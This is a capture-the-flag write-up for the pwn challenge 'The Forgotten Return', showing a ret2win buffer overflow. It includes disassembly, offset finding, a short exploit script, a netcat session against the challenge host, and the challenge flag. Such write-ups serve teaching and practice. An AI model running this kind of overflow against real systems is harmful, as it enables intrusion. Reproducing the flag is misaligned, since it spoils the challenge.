# The Forgotten Return

**Event:** RedReaper Qualification 2026
**Category:** pwn
**Flag:** `RxR{c90f3318-c91d-463d-8daf-d393e27493ec}`

---

A 32-bit ELF that reads 200 bytes into a stack buffer and ships a `win()` function sitting right
next to the vulnerable one. Overflow the buffer, point the saved return at `win`, done.

## Reading the binary

```session
$ file the-forgotten-return
the-forgotten-return: ELF 32-bit LSB executable, Intel i386 ... with debug_info, not stripped
```

Not stripped, with debug info, so the function table is just handed over:

```
080491c6 T win
0804921d T vulnerable
0804927f T main
```

```
RELRO: Partial RELRO
Stack: No canary found
NX:    NX enabled
PIE:   No PIE (0x8048000)
```

::: insight
No canary, no PIE, and a `read()` in the program - that's basically the answer before the
disassembly even starts.
:::

## The vulnerable function and the win condition

```asm title="vulnerable()"
08049233  sub  esp, 0x4
08049236  push 0xc8             ; 200
0804923b  lea  eax, [ebp-0x4c]  ; buffer
0804923e  push eax
0804923f  push 0
08049241  call read
```

200 bytes into a buffer 76 (`0x4c`) bytes below the frame pointer. Saved EBP sits 4 bytes above the
buffer's end, and the return address 4 bytes above that - so the distance from the top of the
buffer to the return address is `0x4c + 4 = 80` bytes.

```asm title="win()"
080491c6  push ebp
080491cf  push "FLAG"
080491d4  call getenv
080491ef  cmp  [ebp-0xc], 0
080491f3  je   ...+0x44          ; getenv returned NULL
080491f8  push [ebp-0xc]
080491fb  push "[+] Flag: %s"
08049200  call printf
```

`getenv("FLAG")` then `printf("%s")` - no leak to build, no check to clear. Running the exploit
locally with `FLAG` unset confirms it: `win()` still gets reached and prints `[-] FLAG environment
variable is not set.` So the live service's output *is* the instance's own environment variable,
not a string baked into the file - that's the value to submit, not anything you could've pulled
out of the binary by itself.

## Finding the offset

A cyclic pattern through the same `read` and a quick crash settles the arithmetic:

```python
from pwn import *
p = process(['./the-forgotten-return'])
p.recvuntil(b'Enter your message: ')
p.send(cyclic(200))
p.wait()
print(hex(p.corefile.pc), cyclic_find(p.corefile.pc))   # 0x61616175 80
```

`0x61616175` is `u a a a`, the cyclic chunk starting at index 80 - matching the frame math exactly.

## The shot

```python title="solve.py"
#!/usr/bin/env python3
"""The Forgotten Return: ret2win, offset 80, win @ 0x080491c6."""
import sys
sys.stdout.buffer.write(b'A' * 80 + (0x080491c6).to_bytes(4, 'little'))
```

```session
$ python3 solve.py | nc 80.241.212.197 10847
================================
       THE FORGOTTEN RETURN
================================
Enter your message: Message received.

[+] You found the forgotten return!
[+] Flag: RxR{c90f3318-c91d-463d-8daf-d393e27493ec}
```

::: pitfall
The instance banner shows `Verified flag: RxR{R4lly_i_g0t_219_kdn4h}` - the challenge id baked
right in gives it away as bait. And `_start` computes `main` with `lea eax,[ebx-0x2f17]` through a
`__wrap_main` stub that just `jmp`s to it, which looked for a minute like a hidden entry point. It
isn't - it's just the `-Wl,--wrap=main` the binary was linked with, confirmed by the debug symbol
names.
:::

## Flag

```
RxR{c90f3318-c91d-463d-8daf-d393e27493ec}
```
